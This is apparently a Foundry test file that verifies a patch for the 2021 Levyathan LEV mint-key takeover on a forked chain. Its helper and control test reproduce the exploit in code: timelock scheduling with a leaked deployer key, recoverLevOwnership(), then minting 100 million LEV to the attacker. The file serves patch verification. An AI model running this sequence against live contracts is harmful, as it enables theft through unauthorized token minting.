// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Levyathan (July 2021) LEV mint-key takeover.
//
// The fix (patch/fix.diff): MasterChef no longer has recoverLevOwnership(), the function
// that handed LEVToken's ownership (the only key that can mint LEV) to whoever owned
// MasterChef. LEV's owner stays MasterChef for good, so LEV can only be minted by
// MasterChef's own reward emission. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-07-Levyathan_exp --match-path test/Levyathan_patch.sol -vv

interface ITimelockP {
    function schedule(address target, uint256 value, bytes calldata data, bytes32 predecessor, bytes32 salt, uint256 delay)
        external;
    function execute(address target, uint256 value, bytes calldata payload, bytes32 predecessor, bytes32 salt)
        external
        payable;
    function hashOperation(address target, uint256 value, bytes calldata data, bytes32 predecessor, bytes32 salt)
        external
        pure
        returns (bytes32);
    function isOperationDone(bytes32 id) external view returns (bool);
}

interface ILEVP {
    function mint(address receiver, uint256 amount) external;
    function owner() external view returns (address);
    function totalSupply() external view returns (uint256);
    function balanceOf(address a) external view returns (uint256);
}

interface IMasterChefP {
    function recoverLevOwnership() external;
    function owner() external view returns (address);
    function syrup() external view returns (address);
    function updateMultiplier(uint256 multiplierNumber) external;
    function bonusMultiplier() external view returns (uint256);
    function poolLength() external view returns (uint256);
    function emergencyWithdraw(uint256 pid) external;
}

contract LevyathanPatchTest is Test {
    ILEVP constant LEV = ILEVP(0x304c62b5B030176F8d328d3A01FEaB632FC929BA);
    IMasterChefP constant MASTERCHEF = IMasterChefP(0xA3fDF7F376F4BFD38D7C4A5cf8AAb4dE68792fd4);
    ITimelockP constant TIMELOCK = ITimelockP(0x16149999C85c3E3f7d1B9402a4c64d125877d89D);
    address constant ATTACKER = 0x7507f84610f6D656a70eb8CDEC044674799265D3;
    address constant DEPLOYER = 0x6DeBA0F8aB4891632fB8d381B27eceC7f7743A14; // leaked proposer/executor key
    bytes32 constant SALT = 0xf6ee06c6a62a6a42d1ad9d321d45c4f92a7a215509c850ee36fb025ba767a764;
    uint256 constant MINT_AMOUNT = 100_000_000 ether; // 1e26 LEV, as in the PoC

    string constant PATCHED_RUNTIME = "patch/runtime/0xa3fdf7f376f4bfd38d7c4a5cf8aab4de68792fd4.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 9_545_966);
        vm.label(address(MASTERCHEF), "MasterChef");
        vm.label(address(LEV), "LEV");
        vm.label(address(TIMELOCK), "Timelock");
        vm.label(DEPLOYER, "Deployer");
        vm.label(ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(address(MASTERCHEF), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Steps 1-3 of the PoC (unchanged by the patch): with the leaked Deployer key, schedule
    /// MasterChef.transferOwnership(attacker) through the timelock, wait out the 2-day delay,
    /// execute it. MasterChef's owner is then the attacker EOA.
    function _hijackMasterChef() internal {
        bytes memory data = abi.encodeWithSignature("transferOwnership(address)", ATTACKER);
        vm.startPrank(DEPLOYER);
        TIMELOCK.schedule(address(MASTERCHEF), 0, data, bytes32(0), SALT, 172_800);
        vm.roll(9_600_775);
        vm.warp(block.timestamp + 172_800);
        TIMELOCK.execute(address(MASTERCHEF), 0, data, bytes32(0), SALT);
        vm.stopPrank();
        assertTrue(TIMELOCK.isOperationDone(TIMELOCK.hashOperation(address(MASTERCHEF), 0, data, bytes32(0), SALT)));
        assertEq(MASTERCHEF.owner(), ATTACKER, "MasterChef owner is the attacker");
    }

    /// Control: on the original MasterChef the attacker pulls the LEV mint key and mints 1e26 LEV.
    function test_vulnerable_mintsUnlimitedLev() public {
        uint256 supplyBefore = LEV.totalSupply();
        _hijackMasterChef();
        vm.startPrank(ATTACKER);
        MASTERCHEF.recoverLevOwnership();
        LEV.mint(ATTACKER, MINT_AMOUNT);
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: LEV supply before", supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: LEV supply after", LEV.totalSupply(), 18);
        emit log_named_decimal_uint("vulnerable: attacker LEV", LEV.balanceOf(ATTACKER), 18);
        assertEq(LEV.owner(), ATTACKER, "LEV mint key moved to the attacker EOA");
        assertEq(LEV.balanceOf(ATTACKER), MINT_AMOUNT, "attacker minted 100,000,000 LEV");
        assertEq(LEV.totalSupply(), supplyBefore + MINT_AMOUNT);
    }

    /// The patched MasterChef: same attack; the mint key cannot be pulled, so mint() is refused.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = LEV.totalSupply();
        uint256 attackerBefore = LEV.balanceOf(ATTACKER);
        _hijackMasterChef();

        vm.startPrank(ATTACKER);
        // recoverLevOwnership() no longer exists: no selector matches, no fallback -> empty revert.
        vm.expectRevert(bytes(""));
        MASTERCHEF.recoverLevOwnership();
        // LEV's owner is still MasterChef, so the attacker cannot mint.
        vm.expectRevert("Ownable: caller is not the owner");
        LEV.mint(ATTACKER, MINT_AMOUNT);
        vm.stopPrank();

        emit log_named_address("patched: LEV owner", LEV.owner());
        emit log_named_decimal_uint("patched: LEV supply before", supplyBefore, 18);
        emit log_named_decimal_uint("patched: LEV supply after", LEV.totalSupply(), 18);
        emit log_named_decimal_uint("patched: attacker LEV", LEV.balanceOf(ATTACKER), 18);
        assertEq(LEV.owner(), address(MASTERCHEF), "the LEV mint key stays with MasterChef");
        assertEq(LEV.totalSupply(), supplyBefore, "no LEV minted");
        assertEq(LEV.balanceOf(ATTACKER), attackerBefore, "attacker gains nothing");
    }

    /// Everything else still works: the timelock still administers MasterChef, MasterChef
    /// keeps the LEV mint key its reward emission uses (updatePool() calls lev.mint()), and
    /// the remaining MasterChef functions dispatch as before. (The PoC's anvil state holds only
    /// the slots the PoC touched, so updatePool() itself cannot run here: pool 0's lpToken,
    /// cakePerBlock etc. are not in the snapshot.)
    function test_patched_governanceAndRewardMintingStillWork() public {
        _applyPatch();
        assertEq(MASTERCHEF.owner(), address(TIMELOCK));
        assertEq(MASTERCHEF.poolLength(), 7, "MasterChef state reads unchanged");

        // The timelock (MasterChef's owner) still runs MasterChef admin functions.
        vm.prank(address(TIMELOCK));
        MASTERCHEF.updateMultiplier(2);
        assertEq(MASTERCHEF.bonusMultiplier(), 2);

        // MasterChef is still LEV's owner and can mint rewards, as updatePool() does.
        address syrup = MASTERCHEF.syrup();
        uint256 supplyBefore = LEV.totalSupply();
        vm.prank(address(MASTERCHEF));
        LEV.mint(syrup, 1000 ether);
        assertEq(LEV.totalSupply(), supplyBefore + 1000 ether, "MasterChef mints LEV rewards");
        assertEq(LEV.owner(), address(MASTERCHEF), "LEV owner unchanged");

        // A staker can still leave pool 4 through emergencyWithdraw (its behaviour is unchanged).
        address user2 = 0x2db0500e1942626944efB106D6A66755802Cef20;
        vm.prank(user2);
        MASTERCHEF.emergencyWithdraw(4);
    }
}
